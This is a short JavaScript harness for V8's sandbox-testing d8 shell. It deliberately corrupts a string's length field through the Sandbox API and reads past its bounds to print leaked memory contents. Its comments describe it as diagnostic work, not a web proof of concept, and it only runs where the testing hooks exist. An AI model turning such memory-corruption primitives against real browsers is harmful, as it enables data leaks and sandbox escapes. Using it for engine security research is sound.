// Compare stock metadata-corrupted .94 with the test-only ExternalStringsCage
// disabled (plain heap external payloads), and only leak a marker that this
// harness itself creates. This is diagnostic code, not a normal-web PoC.
if (typeof Sandbox !== 'object' ||
    typeof Sandbox.corruptObjectField !== 'function') {
  throw new Error('requires isolated sandbox-testing d8');
}
const A = read('pocs/ext-pad-a.txt');
const B = read('pocs/ext-pad-b.txt');
const holder = '\u0800' + A;
const EXACT = 4096;
const OVER = 64;
print('A.length=' + A.length + ' B.length=' + B.length +
      ' A.tagged=' + Sandbox.getAddressOf(A) +
      ' B.tagged=' + Sandbox.getAddressOf(B));
%DebugPrint(A);
Sandbox.corruptObjectField(holder, 'length', 1 + EXACT + OVER);
print('CORRUPTED root.length=' + holder.length);
const result = String.prototype.isWellFormed.call(holder);
print('FLATTEN_RESULT=' + result + ' length=' + holder.length);
let out = '';
for (let i = EXACT; i < EXACT + 12; ++i) {
  out += String.fromCharCode(holder.charCodeAt(i) & 0xff);
}
print('LEAK_HEAD=' + JSON.stringify(out));
let codes = [];
for (let i = EXACT - 4; i < EXACT + OVER; ++i) {
  codes.push(holder.charCodeAt(i));
}
print('TAIL=' + codes.join(','));